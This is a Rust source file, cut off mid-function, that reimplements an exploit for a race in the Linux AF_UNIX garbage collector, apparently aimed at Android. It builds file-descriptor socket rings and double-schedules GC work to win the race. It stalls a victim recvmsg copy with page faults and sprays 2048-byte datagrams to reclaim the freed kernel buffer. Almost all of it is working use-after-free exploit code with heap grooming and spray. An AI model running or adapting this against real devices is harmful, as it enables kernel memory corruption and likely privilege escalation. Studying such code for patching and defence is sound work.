//! Clean-room Rust reimplementation of the ring/oracle race topology
//! described by the public EK-53361 PoC (sgkdev/bad_garbage, race.c):
//!
//!   A socketpair + n self-bound DGRAM ring nodes + a B handle socket +
//!   a canary node c[0].  double_schedule() queues two unix_gc works with
//!   a spin between them (the gc_in_progress desync); peekn(B) recovers
//!   the ring head fds, close(B) drops the handle refs, and canary_empty()
//!   reports whether the GC collected the whole SCC.
//!
//! Only the topology/mechanism is reimplemented; no code is copied.

use crate::ffi::*;
use std::os::raw::{c_int, c_void};

pub const VICTIM_LEN: usize = 2048;

struct Node {
    fd: c_int,
    addr: SockAddrUn,
    alen: u32,
}

pub struct Graph {
    pub a_send: c_int,
    pub b: c_int,
    pub barrier: [c_int; 2],
}

fn make_addr(name: &str) -> (SockAddrUn, u32) {
    let mut a = SockAddrUn {
        family: AF_UNIX as u16,
        path: [0u8; 108],
    };
    let nb = name.as_bytes();
    a.path[1..1 + nb.len()].copy_from_slice(nb);
    (a, (2 + 1 + nb.len()) as u32)
}

fn bind_node(tag: u32, gen: u32) -> Option<Node> {
    let fd = unsafe { socket(AF_UNIX, SOCK_DGRAM, 0) };
    if fd < 0 {
        return None;
    }
    let (addr, alen) = make_addr(&format!("ek53361-{gen}-{tag:08x}"));
    if unsafe { bind(fd, &addr, alen) } != 0 {
        unsafe {
            close(fd);
        }
        return None;
    }
    Some(Node { fd, addr, alen })
}

fn send_to(node: &Node, data: &[u8], fds: &[c_int]) -> bool {
    let one = [b'X'];
    let dv: &[u8] = if data.is_empty() { &one } else { data };
    let mut iov = Iovec {
        base: dv.as_ptr() as *mut c_void,
        len: dv.len(),
    };
    let mut control = vec![0u8; if fds.is_empty() { 0 } else { 16 + ((fds.len() * 4 + 7) & !7) }];
    unsafe {
        let mut ctrl_ptr = std::ptr::null_mut();
        let mut ctrl_len = 0usize;
        if !fds.is_empty() {
            let c = control.as_mut_ptr() as *mut Cmsghdr;
            (*c).len = 16 + fds.len() * 4;
            (*c).level = SOL_SOCKET;
            (*c).typ = SCM_RIGHTS;
            let p = control.as_mut_ptr().add(16) as *mut c_int;
            for (i, fd) in fds.iter().enumerate() {
                *p.add(i) = *fd;
            }
            ctrl_ptr = control.as_mut_ptr() as *mut c_void;
            ctrl_len = control.len();
        }
        let msg = Msghdr {
            name: &node.addr as *const SockAddrUn as *mut c_void,
            namelen: node.alen,
            iov: &mut iov,
            iovlen: 1,
            control: ctrl_ptr,
            controllen: ctrl_len,
            flags: 0,
        };
        sendmsg(node.fd, &msg, MSG_NOSIGNAL) == dv.len() as isize
    }
}

fn send_data_to(node: &Node, data: &[u8]) -> bool {
    send_to(node, data, &[])
}

fn send_fds_to(node: &Node, fds: &[c_int]) -> bool {
    send_to(node, &[], fds)
}

/// Build the SCC ring.  Returns the A send end, the B handle and the
/// oracle barrier pair; all other userspace references are closed.
pub fn build_ring(n: usize, k: usize, gen: u32, groom_fd: c_int) -> Option<Graph> {
    if n < 4 || k < 2 || k + 2 >= n {
        return None;
    }
    let mut sp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sp.as_mut_ptr()) } != 0 {
        return None;
    }
    let a_infl = sp[0];
    let a_send = sp[1];
    let b = match bind_node(0xB0000, gen) {
        Some(x) => x,
        None => {
            unsafe {
                close(a_infl);
                close(a_send);
            }
            return None;
        }
    };
    let mut barrier = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, barrier.as_mut_ptr()) } != 0 {
        unsafe {
            close(a_infl);
            close(a_send);
            close(b.fd);
        }
        return None;
    }
    let mut c: Vec<Node> = Vec::with_capacity(n);
    for j in 0..n {
        match bind_node(j as u32, gen) {
            Some(x) => c.push(x),
            None => {
                unsafe {
                    close(a_infl);
                    close(a_send);
                    close(b.fd);
                    close(barrier[0]);
                    close(barrier[1]);
                }
                for nd in c {
                    unsafe {
                        close(nd.fd);
                    }
                }
                return None;
            }
        }
    }

    let vdata = vec![0x42u8; VICTIM_LEN];
    let marker = [0x47u8; 2048];
    if groom_fd >= 0 {
        for _ in 0..400 {
            let _ = unsafe {
                send(
                    groom_fd,
                    marker.as_ptr() as *const c_void,
                    marker.len(),
                    MSG_DONTWAIT | MSG_NOSIGNAL,
                )
            };
        }
    }
    let mut ok = send_data_to(&c[0], b"x");
    ok = ok && send_fds_to(&c[1], &[c[0].fd]);
    // Victim skb S (2048-byte payload + fd B) lands in A's receive queue.
    ok = ok && send_data_fds(a_send, &vdata, &[b.fd]);
    if groom_fd >= 0 {
        for _ in 0..8 {
            let _ = unsafe {
                send(
                    groom_fd,
                    marker.as_ptr() as *const c_void,
                    marker.len(),
                    MSG_DONTWAIT | MSG_NOSIGNAL,
                )
            };
        }
    }
    for st in 3..=k {
        let j = st - 2;
        ok = ok && send_fds_to(&c[j + 1], &[c[j].fd]);
        if !ok {
            break;
        }
    }
    ok = ok && send_fd(a_send, c[k - 1].fd);
    ok = ok && send_fds_to(&c[k], &[a_infl]);
    for st in (k + 3)..=(n + 1) {
        let j = st - 3;
        ok = ok && send_fds_to(&c[j + 1], &[c[j].fd]);
        if !ok {
            break;
        }
    }
    ok = ok && send_fds_to(&b, &[a_infl, c[0].fd]);
    ok = ok && send_fds_to(&b, &[c[n - 1].fd]);
    ok = ok && send_fds_to(&c[0], &[b.fd]);

    if !ok {
        unsafe {
            close(a_infl);
            close(a_send);
            close(b.fd);
            close(barrier[0]);
            close(barrier[1]);
        }
        for nd in c {
            unsafe {
                close(nd.fd);
            }
        }
        return None;
    }

    unsafe {
        close(a_infl);
    }
    for nd in c {
        unsafe {
            close(nd.fd);
        }
    }
    Some(Graph {
        a_send,
        b: b.fd,
        barrier,
    })
}

/// Short non-optimizable spin; the public PoC's close/resurrect delays are
/// counts of this loop (close working band 200..2000).
pub fn spin(n: u64) {
    let mut i: u64 = 0;
    while i < n {
        unsafe {
            std::ptr::read_volatile(&i);
        }
        i = i.wrapping_add(1);
    }
}

pub fn double_schedule(close_delay: u64) {
    let mut sp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sp.as_mut_ptr()) } != 0 {
        return;
    }
    unsafe {
        close(sp[0]);
    }
    spin(close_delay);
    unsafe {
        close(sp[1]);
    }
}

fn peekn(sock: c_int, out: &mut [c_int]) -> c_int {
    recv_fds(sock, MSG_PEEK | MSG_DONTWAIT, out)
}

fn canary_empty(sock: c_int) -> bool {
    let mut f = [-1i32; 8];
    let n = recv_fds(sock, MSG_PEEK | MSG_DONTWAIT, &mut f);
    if n < 0 {
        return true;
    }
    for fd in f.iter().take(n as usize) {
        if *fd >= 0 {
            unsafe {
                close(*fd);
            }
        }
    }
    false
}

fn oracle_barrier(r: c_int, w: c_int, passfd: c_int) {
    if w < 0 || passfd < 0 {
        return;
    }
    let _ = send_fd(w, passfd);
    let mut f = [-1i32; 8];
    let n = recv_fds(r, MSG_DONTWAIT, &mut f);
    if n > 0 {
        for fd in f.iter().take(n as usize) {
            if *fd >= 0 {
                unsafe {
                    close(*fd);
                }
            }
        }
    }
}

fn arg_u64(args: &[String], key: &str, default: u64) -> u64 {
    let mut it = args.iter();
    while let Some(a) = it.next() {
        if a == key {
            return it.next().and_then(|v| v.parse().ok()).unwrap_or(default);
        }
    }
    default
}

fn arg_str<'a>(args: &'a [String], key: &str, default: &'a str) -> String {
    let mut it = args.iter();
    while let Some(a) = it.next() {
        if a == key {
            if let Some(v) = it.next() {
                return v.clone();
            }
        }
    }
    default.to_string()
}

fn run_window(
    n: usize,
    k: usize,
    close_delay: u64,
    resurrect: u64,
    duration_ns: i64,
    passfd: c_int,
    gen: &mut u32,
) -> (u64, u64) {
    let end = mono_ns() + duration_ns;
    let mut wins: u64 = 0;
    let mut tries: u64 = 0;
    while mono_ns() < end {
        let g = match build_ring(n, k, *gen, -1) {
            Some(g) => g,
            None => {
                *gen = gen.wrapping_add(1);
                continue;
            }
        };
        *gen = gen.wrapping_add(1);
        let mut b = g.b;
        let mut since = 0usize;
        loop {
            if mono_ns() >= end || since >= 2000 {
                break;
            }
            since += 1;
            tries += 1;

            double_schedule(close_delay);
            spin(resurrect);

            let mut head = [-1i32; 4];
            let hn = peekn(b, &mut head);
            if hn < 2 {
                unsafe {
                    close(b);
                }
                break;
            }
            let a_dup = head[0];
            let canary = head[1];
            unsafe {
                close(b);
            }

            let mut win = canary_empty(canary);
            if !win {
                oracle_barrier(g.barrier[0], g.barrier[1], passfd);
                win = canary_empty(canary);
            }

            if win {
                wins += 1;
                unsafe {
                    close(a_dup);
                    close(canary);
                }
                break;
            }

            let rec = recv_fd(a_dup, MSG_PEEK | MSG_DONTWAIT);
            unsafe {
                close(a_dup);
                close(canary);
            }
            if rec >= 0 {
                b = rec;
                continue;
            }
            break;
        }
        unsafe {
            close(g.a_send);
            close(g.barrier[0]);
            close(g.barrier[1]);
        }
    }
    (wins, tries)
}

pub fn ringcal(args: &[String]) {
    raise_nofile(20_000);
    let secs = arg_u64(args, "--seconds", 5);
    let close_delay = arg_u64(args, "--close-delay", 1000);
    let resurrect = arg_u64(args, "--resurrect", 10_000);
    let fire_delay = arg_u64(args, "--fire-delay", 0);
    let no_load = arg_u64(args, "--no-load", 0) != 0;
    let n = arg_u64(args, "--n", 300) as usize;
    let k = arg_u64(args, "--k", 30) as usize;
    let sweep = arg_u64(args, "--sweep", 0) != 0;

    let mut pass = [0i32; 2];
    if unsafe { pipe(pass.as_mut_ptr()) } != 0 {
        eprintln!("pipe failed");
        return;
    }
    let mut gen: u32 = 0;

    if sweep {
        let closes = [200u64, 500, 1000, 2000];
        let ress = [1u64, 100, 1000, 10_000, 100_000, 1_000_000];
        for &c in &closes {
            for &r in &ress {
                let (w, t) = run_window(
                    n,
                    k,
                    c,
                    r,
                    secs as i64 * 1_000_000_000,
                    pass[0],
                    &mut gen,
                );
                println!(
                    "[ringcal] close={c} res={r} wins={w} tries={t} rate={:.2}%",
                    100.0 * w as f64 / t.max(1) as f64
                );
            }
        }
        return;
    }

    let (wins, tries) = run_window(
        n,
        k,
        close_delay,
        resurrect,
        secs as i64 * 1_000_000_000,
        pass[0],
        &mut gen,
    );
    println!(
        "[ringcal] n={n} k={k} close={close_delay} res={resurrect} wins={wins} tries={tries} rate={:.2}%",
        100.0 * wins as f64 / tries.max(1) as f64
    );
}

// ── victim integration (race_run ordering) ─────────────────────────────

use std::sync::atomic::{AtomicBool, AtomicI32, AtomicI64, Ordering};
use std::sync::Arc;

struct Victim {
    fire: AtomicBool,
    adup: AtomicI32,
    serviced: AtomicBool,
    done: AtomicBool,
    count: AtomicI32,
    dur_ns: AtomicI64,
    map: usize,
    pages: usize,
}

fn victim_thread(v: Arc<Victim>) {
    pin_cpu(1);
    loop {
        while !v.fire.load(Ordering::Acquire) {
            std::hint::spin_loop();
        }
        v.fire.store(false, Ordering::Relaxed);
        let adup = v.adup.load(Ordering::Relaxed);
        v.done.store(false, Ordering::Relaxed);
        v.serviced.store(true, Ordering::Release);
        let mut fds = [-1i32; 8];
        let t0 = mono_ns();
        let n = if adup >= 0 {
            recv_fds_scatter(
                adup,
                MSG_PEEK | MSG_DONTWAIT,
                v.map as *mut u8,
                v.pages,
                &mut fds,
            )
        } else {
            -1
        };
        let t1 = mono_ns();
        v.dur_ns.store(t1 - t0, Ordering::Release);
        v.count.store(n, Ordering::Release);
        for fd in fds.iter().take(n.max(0) as usize) {
            if *fd >= 0 {
                unsafe {
                    close(*fd);
                }
            }
        }
        v.done.store(true, Ordering::Release);
    }
}

struct Spray {
    on: AtomicBool,
    snd: i32,
}

fn spray_thread(s: Arc<Spray>, cpu: usize) {
    pin_cpu(cpu);
    let data = [0x47u8; 2048];
    loop {
        if !s.on.load(Ordering::Acquire) {
            std::hint::spin_loop();
            continue;
        }
        let n = unsafe {
            send(
                s.snd,
                data.as_ptr() as *const c_void,
                data.len(),
                MSG_DONTWAIT | MSG_NOSIGNAL,
            )
        };
        if n < 0 {
            std::hint::spin_loop();
        }
    }
}

fn drain_thread(fd: c_int) {
    pin_cpu(6);
    let mut buf = [0u8; 2048];
    loop {
        let n = unsafe { recv(fd, buf.as_mut_ptr() as *mut c_void, buf.len(), MSG_DONTWAIT) };
        if n < 0 {
            std::hint::spin_loop();
        }
    }
}

fn groom_churn(peer: c_int, snd: c_int, on: Arc<AtomicBool>, cpu: usize) {
    pin_cpu(cpu);
    let mut buf = [0u8; 2048];
    let data = [0x47u8; 2048];
    loop {
        if !on.load(Ordering::Acquire) {
            std::hint::spin_loop();
            continue;
        }
        let mut freed = 0;
        for _ in 0..4 {
            let n = unsafe { recv(peer, buf.as_mut_ptr() as *mut c_void, buf.len(), MSG_DONTWAIT) };
            if n >= 0 {
                freed += 1;
            }
        }
        for _ in 0..8 {
            let _ = unsafe {
                send(
                    snd,
                    data.as_ptr() as *const c_void,
                    data.len(),
                    MSG_DONTWAIT | MSG_NOSIGNAL,
                )
            };
        }
        if freed == 0 {
            std::hint::spin_loop();
        }
    }
}

fn oracle(canary: c_int, br: c_int, bw: c_int, passfd: c_int) -> (bool, i32) {
    if canary_empty(canary) {
        return (true, 1);
    }
    oracle_barrier(br, bw, passfd);
    if canary_empty(canary) {
        return (true, 3);
    }
    (false, 0)
}

/// Full race_run ordering with the fault-stalled victim and a marker spray:
///   double_schedule -> spin -> peekn(B) -> close(B) -> fire V -> oracle.
/// On a win, scan the fault map: bytes that differ from the original victim
/// payload (0x42) at the copied one-byte-per-page positions are evidence the
/// victim skb data was freed and reclaimed during the copy.
pub fn ringrace(args: &[String]) {
    use std::io::Write as _;
    raise_nofile(20_000);
    pin_cpu(0);

    let secs = arg_u64(args, "--seconds", 5);
    let close_delay = arg_u64(args, "--close-delay", 1000);
    let resurrect = arg_u64(args, "--resurrect", 10_000);
    let fire_delay = arg_u64(args, "--fire-delay", 0);
    let no_load = arg_u64(args, "--no-load", 0) != 0;
    let n = arg_u64(args, "--n", 300) as usize;
    let k = arg_u64(args, "--k", 30) as usize;
    let pages: usize = 1024;
    let len = pages * 4096;
    let path = "/data/local/tmp/ek53361_ringmap";

    {
        let mut f = std::fs::File::create(path).expect("create ring fault map");
        f.write_all(&vec![0x41u8; len]).expect("write ring fault map");
        f.sync_all().expect("sync ring fault map");
    }
    let file = std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open(path)
        .expect("open ring fault map");
    use std::os::unix::io::AsRawFd;
    let ffd = file.as_raw_fd();
    let map = unsafe {
        mmap(
            std::ptr::null_mut(),
            len,
            PROT_READ | PROT_WRITE,
            MAP_PRIVATE,
            ffd,
            0,
        )
    };
    assert!(map as isize != -1, "ring fault mmap failed");
    unsafe {
        let _ = madvise(map, len, MADV_DONTNEED);
        let _ = madvise(map, len, MADV_RANDOM);
    }

    let victim = Arc::new(Victim {
        fire: AtomicBool::new(false),
        adup: AtomicI32::new(-1),
        serviced: AtomicBool::new(false),
        done: AtomicBool::new(false),
        count: AtomicI32::new(-1),
        dur_ns: AtomicI64::new(0),
        map: map as usize,
        pages,
    });
    {
        let v = victim.clone();
        std::thread::spawn(move || victim_thread(v));
    }

    let mut sp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sp.as_mut_ptr()) } != 0 {
        eprintln!("spray socketpair failed");
        return;
    }
    let sndbuf: i32 = 1 << 20;
    unsafe {
        let _ = setsockopt(
            sp[0],
            SOL_SOCKET,
            SO_SNDBUF,
            &sndbuf as *const i32 as *const c_void,
            4,
        );
    }
    let spray = Arc::new(Spray {
        on: AtomicBool::new(false),
        snd: sp[0],
    });
    for cpu in [2usize, 3] {
        let s = spray.clone();
        std::thread::spawn(move || spray_thread(s, cpu));
    }
    {
        let peer = sp[1];
        std::thread::spawn(move || drain_thread(peer));
    }
    let mut gsp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, gsp.as_mut_ptr()) } != 0 {
        eprintln!("groom socketpair failed");
        return;
    }
    unsafe {
        let _ = setsockopt(
            gsp[0],
            SOL_SOCKET,
            SO_SNDBUF,
            &sndbuf as *const i32 as *const c_void,
            4,
        );
    }
    let groom_fd = gsp[0];
    let groom_on = Arc::new(AtomicBool::new(false));
    for cpu in [0usize, 4, 5] {
        let g = groom_on.clone();
        let peer = gsp[1];
        std::thread::spawn(move || groom_churn(peer, groom_fd, g, cpu));
    }

    let mut pass = [0i32; 2];
    if unsafe { pipe(pass.as_mut_ptr()) } != 0 {
        eprintln!("pipe failed");
        return;
    }

    let end = mono_ns() + secs as i64 * 1_000_000_000;
    let mut gen: u32 = 0;
    let mut wins: u64 = 0;
    let mut tries: u64 = 0;

    while mono_ns() < end {
        pin_cpu(0);
        let g = match build_ring(n, k, gen, groom_fd) {
            Some(g) => g,
            None => {
                gen = gen.wrapping_add(1);
                continue;
            }
        };
        gen = gen.wrapping_add(1);
        pin_cpu(7);
        let mut b = g.b;
        let mut since = 0usize;
        loop {
            if mono_ns() >= end || since >= 2000 {
                break;
            }
            since += 1;
            tries += 1;
            unsafe {
                let _ = madvise(map, len, MADV_DONTNEED);
            }
            // Drop the file's page-cache pages so V's copy takes major faults.
            unsafe {
                let _ = posix_fadvise(ffd, 0, len as i64, POSIX_FADV_DONTNEED);
            }

            double_schedule(close_delay);
            spin(resurrect);

            let mut head = [-1i32; 4];
            let hn = peekn(b, &mut head);
            if hn < 2 {
                unsafe {
                    close(b);
                }
                break;
            }
            let a_dup = head[0];
            let canary = head[1];
            unsafe {
                close(b);
            }

            // Optionally delay the victim so its ~6 ms copy ends near the
            // hitlist purge (which follows close(B) a few ms later).
            spin(fire_delay);

            // fire V, then run the oracle while its fault-paced copy is in flight
            victim.adup.store(a_dup, Ordering::Relaxed);
            victim.done.store(false, Ordering::Relaxed);
            victim.serviced.store(false, Ordering::Relaxed);
            victim.fire.store(true, Ordering::Release);
            while !victim.serviced.load(Ordering::Acquire) {
                std::hint::spin_loop();
            }
            if !no_load {
                spray.on.store(true, Ordering::Release);
                groom_on.store(true, Ordering::Release);
            }

            // Wait until V's fault-paced copy has written the first page
            // (the victim payload is 0x42), so the oracle's GC runs while
            // the copy is still in flight.
            let poll_end = mono_ns() + 2_000_000;
            while mono_ns() < poll_end {
                if unsafe { *(map as *mut u8) } == 0x42 {
                    break;
                }
                std::hint::spin_loop();
            }

            let (win, stage) = oracle(canary, g.barrier[0], g.barrier[1], pass[0]);

            while !victim.done.load(Ordering::Acquire) {
                std::hint::spin_loop();
            }
            spray.on.store(false, Ordering::Release);
            groom_on.store(false, Ordering::Release);

            if win {
                wins += 1;
                let vcount = victim.count.load(Ordering::Acquire);
                let vdur = victim.dur_ns.load(Ordering::Acquire);
                let mut changed = 0usize;
                let mut first = -1i32;
                let mut marks = 0usize;
                for i in 0..pages {
                    let byte = unsafe { *(map as *mut u8).add(i * 4096) };
                    if byte != 0x42 {
                        changed += 1;
                        if first < 0 {
                            first = i as i32;
                        }
                        if byte == 0x47 {
                            marks += 1;
                        }
                    }
                }
                println!(
                    "[ringrace] WIN stage={stage} try={tries} vcount={vcount} vdur_us={} changed={changed} marks={marks} first={first}",
                    vdur / 1000
                );
                unsafe {
                    close(a_dup);
                    close(canary);
                }
                break;
            }

            let rec = recv_fd(a_dup, MSG_PEEK | MSG_DONTWAIT);
            unsafe {
                close(a_dup);
                close(canary);
            }
            if rec >= 0 {
                b = rec;
                continue;
            }
            break;
        }
        unsafe {
            close(g.a_send);
            close(g.barrier[0]);
            close(g.barrier[1]);
        }
    }

    println!(
        "[ringrace] n={n} k={k} close={close_delay} res={resurrect} wins={wins} tries={tries}"
    );
}

// ── fault-segmented ring race (lib_fault-style EFAULT window) ──────────
//
// The victim copies S (2048 bytes + fd B) into a segmented destination:
// cold file-backed pages (one byte per iovec, one page fault each) with
// warm anonymous checkpoints between them.  The copy therefore spends
// tens of milliseconds before unix_peek_fds()/scm_fp_dup(), while the
// main thread can read the checkpoint frontier and, if needed, stop the
// copy with EFAULT at a chosen cold block.

use crate::faultmap::FaultMap;

struct VictimSeg {
    fire: AtomicBool,
    adup: AtomicI32,
    serviced: AtomicBool,
    done: AtomicBool,
    count: AtomicI32,
    err_v: AtomicI32,
    dur_ns: AtomicI64,
    t_start: AtomicI64,
    t_end: AtomicI64,
    iov: usize,
    iovlen: usize,
}

fn close_scm_fds(control: &[u8], controllen: usize) {
    if controllen < 16 || control.len() < controllen {
        return;
    }
    unsafe {
        let c = control.as_ptr() as *const Cmsghdr;
        if (*c).level != SOL_SOCKET || (*c).typ != SCM_RIGHTS || (*c).len < 20 {
            return;
        }
        let count = ((*c).len - 16) / 4;
        let p = control.as_ptr().add(16) as *const c_int;
        for i in 0..count.min(16) {
            let fd = *p.add(i);
            if fd >= 0 {
                close(fd);
            }
        }
    }
}

fn victim_seg_thread(v: Arc<VictimSeg>) {
    pin_cpu(1);
    let mut control = vec![0u8; cmsg_space(16)];
    let sp = SchedParam { priority: 0 };
    loop {
        while !v.fire.load(Ordering::Acquire) {
            std::hint::spin_loop();
        }
        v.fire.store(false, Ordering::Relaxed);
        let adup = v.adup.load(Ordering::Relaxed);
        v.done.store(false, Ordering::Relaxed);
        v.count.store(-1, Ordering::Relaxed);
        v.err_v.store(0, Ordering::Relaxed);
        v.serviced.store(true, Ordering::Release);

        let mut msg = Msghdr {
            name: std::ptr::null_mut(),
            namelen: 0,
            iov: v.iov as *mut Iovec,
            iovlen: v.iovlen,
            control: control.as_mut_ptr() as *mut c_void,
            controllen: control.len(),
            flags: 0,
        };
        // SCHED_BATCH while the copy is fault-stalled: it yields to the GC
        // kworker and to the main thread if they land on CPU1.
        unsafe {
            let _ = sched_setscheduler(0, SCHED_BATCH, &sp);
        }
        let t0 = mono_ns();
        v.t_start.store(t0, Ordering::Release);
        let n = if adup >= 0 {
            unsafe { recvmsg(adup, &mut msg, MSG_PEEK | MSG_DONTWAIT) }
        } else {
            -1
        };
        let t1 = mono_ns();
        v.t_end.store(t1, Ordering::Release);
        unsafe {
            let _ = sched_setscheduler(0, SCHED_OTHER, &sp);
        }
        let e = if n < 0 {
            std::io::Error::last_os_error().raw_os_error().unwrap_or(0)
        } else {
            0
        };
        if n >= 0 {
            close_scm_fds(&control, msg.controllen);
        }
        v.count.store(n as i32, Ordering::Release);
        v.err_v.store(e, Ordering::Release);
        v.dur_ns.store(t1 - t0, Ordering::Release);
        v.done.store(true, Ordering::Release);
    }
}

/// Force a scheduling round-trip on every CPU except the victim's, so a
/// queued GC work item (unbound workqueue) actually gets to run before we
/// sample the frontier or start any load.
fn flush_cpus(me: usize) {
    let n = std::thread::available_parallelism()
        .map(|v| v.get())
        .unwrap_or(8);
    for cpu in 2..n {
        pin_cpu(cpu);
        unsafe {
            let _ = sched_yield();
        }
    }
    pin_cpu(me);
}

pub fn ringseg(args: &[String]) {
    raise_nofile(20_000);
    pin_cpu(0);

    let secs = arg_u64(args, "--seconds", 10);
    let close_delay = arg_u64(args, "--close-delay", 1000);
    let resurrect = arg_u64(args, "--resurrect", 10_000);
    let n = arg_u64(args, "--n", 300) as usize;
    let k = arg_u64(args, "--k", 30) as usize;
    let nseg = arg_u64(args, "--segs", 8) as usize;
    let cold = arg_u64(args, "--cold", 125) as usize;
    let warm = arg_u64(args, "--warm", 1) as usize;
    let stop = arg_u64(args, "--stop", 1);
    let arm = arg_u64(args, "--arm", 0) != 0;
    let wait_us = arg_u64(args, "--wait-us", 0);
    let spray_us = arg_u64(args, "--spray-us", 0);
    let flush = arg_u64(args, "--flush", 1) != 0;
    let direct = arg_u64(args, "--direct", 0) != 0;
    let gc_delay_us = arg_u64(args, "--gc-delay-us", 200);
    let gc_every_us = arg_u64(args, "--gc-every-us", 20);
    let gc_storm = arg_u64(args, "--gc-storm", 0) != 0;
    let close_adup = arg_u64(args, "--close-adup", 0) != 0;
    let log_all = arg_u64(args, "--log-all", 0) != 0;
    let stride = arg_u64(args, "--stride", crate::faultmap::PAGE as u64) as usize;
    let path = arg_str(args, "--map", "ek53361_ringseg.bin");

    let segs: Vec<(usize, usize)> = (0..nseg.max(1)).map(|_| (cold, warm)).collect();
    let mut map = match FaultMap::build(&path, &segs, stride) {
        Some(m) => m,
        None => {
            eprintln!("[ringseg] fault map build failed ({path})");
            return;
        }
    };
    println!(
        "[ringseg] map segs={nseg}x({cold}c,{warm}w) iovs={} total={} stride={stride} arm={arm} spray_us={spray_us}",
        map.iovs.len(),
        map.total
    );

    let victim = Arc::new(VictimSeg {
        fire: AtomicBool::new(false),
        adup: AtomicI32::new(-1),
        serviced: AtomicBool::new(false),
        done: AtomicBool::new(true),
        count: AtomicI32::new(-1),
        err_v: AtomicI32::new(0),
        dur_ns: AtomicI64::new(0),
        t_start: AtomicI64::new(0),
        t_end: AtomicI64::new(0),
        iov: map.iovs.as_mut_ptr() as usize,
        iovlen: map.iovs.len(),
    });
    {
        let v = victim.clone();
        std::thread::spawn(move || victim_seg_thread(v));
    }

    // Optional kmalloc-4k marker spray: 2048-byte datagrams copy 0x47 into
    // the skb head's data area, which is exactly where the victim's freed
    // skb payload lived.  If one of these heads takes the freed slot while
    // the victim is copying, the c42/c47 page scan shows it.
    let mut spray: Option<Arc<Spray>> = None;
    if spray_us > 0 {
        let mut sp = [0i32; 2];
        if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sp.as_mut_ptr()) } == 0 {
            let sndbuf: i32 = 1 << 20;
            unsafe {
                let _ = setsockopt(
                    sp[0],
                    SOL_SOCKET,
                    SO_SNDBUF,
                    &sndbuf as *const i32 as *const c_void,
                    4,
                );
            }
            let s = Arc::new(Spray {
                on: AtomicBool::new(false),
                snd: sp[0],
            });
            for cpu in [2usize, 3, 4, 5] {
                let s2 = s.clone();
                std::thread::spawn(move || spray_thread(s2, cpu));
            }
            let peer = sp[1];
            std::thread::spawn(move || drain_thread(peer));
            spray = Some(s);
        }
    }

    let mut pass = [0i32; 2];
    if unsafe { pipe(pass.as_mut_ptr()) } != 0 {
        eprintln!("[ringseg] pipe failed");
        return;
    }

    let end = mono_ns() + secs as i64 * 1_000_000_000;
    let mut gen: u32 = 0;
    let mut wins: u64 = 0;
    let mut tries: u64 = 0;
    let mut gates: u64 = 0;
    let mut stuck: u64 = 0;
    let mut marked: u64 = 0;

    while mono_ns() < end {
        pin_cpu(0);
        let g = match build_ring(n, k, gen, -1) {
            Some(g) => g,
            None => {
                gen = gen.wrapping_add(1);
                continue;
            }
        };
        gen = gen.wrapping_add(1);
        pin_cpu(7);
        let mut b = g.b;
        let mut since = 0usize;
        loop {
            if mono_ns() >= end || since >= 2000 {
                break;
            }
            since += 1;
            tries += 1;
            map.recold();
            if arm {
                map.arm_gate();
            }
            if tries == 0 {
                let p0 = map.probe_page(0);
                let p1 = map.probe_page(1);
                println!("[ringseg] probe try={tries} p0_ns={p0} p1_ns={p1}");
            }

            if !direct {
                double_schedule(close_delay);
                spin(resurrect);
            }

            let mut head = [-1i32; 4];
            let hn = peekn(b, &mut head);
            if hn < 2 {
                unsafe {
                    close(b);
                }
                break;
            }
            let a_dup = head[0];
            let canary = head[1];
            unsafe {
                close(b);
            }

            victim.adup.store(a_dup, Ordering::Relaxed);
            victim.done.store(false, Ordering::Relaxed);
            victim.serviced.store(false, Ordering::Relaxed);
            victim.fire.store(true, Ordering::Release);
            while !victim.serviced.load(Ordering::Acquire) {
                std::hint::spin_loop();
            }

            let (mut win, mut stage) = (false, 0);
            if direct {
                // Fire the collection explicitly inside the victim's copy:
                // closing any AF_UNIX socket reaches unix_gc().  The SCC is
                // already dead (B closed), so this frees S/skb on demand.
                busywait_ns((gc_delay_us * 1000) as i64);
                if close_adup {
                    // Drop the userspace file reference to A while the victim
                    // is inside the syscall (the syscall holds its own ref),
                    // so unix_vertex_dead()'s refcount check can pass.
                    unsafe {
                        close(a_dup);
                    }
                }
                let mut dsp = [0i32; 2];
                if gc_storm {
                    // Keep two GC work items in flight (running + pending) so
                    // one runs with gc_in_progress == false while the victim
                    // is still copying: the desync window.
                    let stop = mono_ns() + 20_000_000;
                    let mut last = 0i64;
                    while !victim.done.load(Ordering::Acquire) && mono_ns() < stop {
                        let now = mono_ns();
                        if now - last >= (gc_every_us * 1000) as i64 {
                            last = now;
                            let mut dsp = [0i32; 2];
                            if unsafe {
                                socketpair(AF_UNIX, SOCK_DGRAM, 0, dsp.as_mut_ptr())
                            } == 0
                            {
                                unsafe {
                                    close(dsp[0]);
                                    close(dsp[1]);
                                }
                            }
                        } else {
                            std::hint::spin_loop();
                        }
                    }
                } else if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, dsp.as_mut_ptr()) } == 0 {
                    unsafe {
                        close(dsp[0]);
                        close(dsp[1]);
                    }
                }
                if let Some(sp) = &spray {
                    sp.on.store(true, Ordering::Release);
                }
            } else {
                let (w, st) = oracle(canary, g.barrier[0], g.barrier[1], pass[0]);
                win = w;
                stage = st;
            }

            let mut f0 = 0;
            let mut f1 = 0;
            let mut wait_us_done = 0i64;
            if win && !direct {
                wins += 1;
                f0 = map.frontier();
                let t_win = mono_ns();
                if flush {
                    flush_cpus(7);
                }
                if wait_us > 0 {
                    busywait_ns((wait_us * 1000) as i64);
                }
                f1 = map.frontier();
                wait_us_done = (mono_ns() - t_win) / 1000;
                if let Some(s) = &spray {
                    // Reclaim window: the GC hitlist purge lands inside the
                    // victim's multi-millisecond copy.
                    s.on.store(true, Ordering::Release);
                    busywait_ns((spray_us * 1000) as i64);
                    s.on.store(false, Ordering::Release);
                }
            }

            if !arm && stop != 0 {
                // Gated mode without a pre-armed gate: stop the copy at
                // its current cold block, before scm_fp_dup().
                map.inject_next();
                gates += 1;
            }

            let budget = if arm { 500_000_000 } else { 300_000_000 };
            let t_done_wait = mono_ns() + budget;
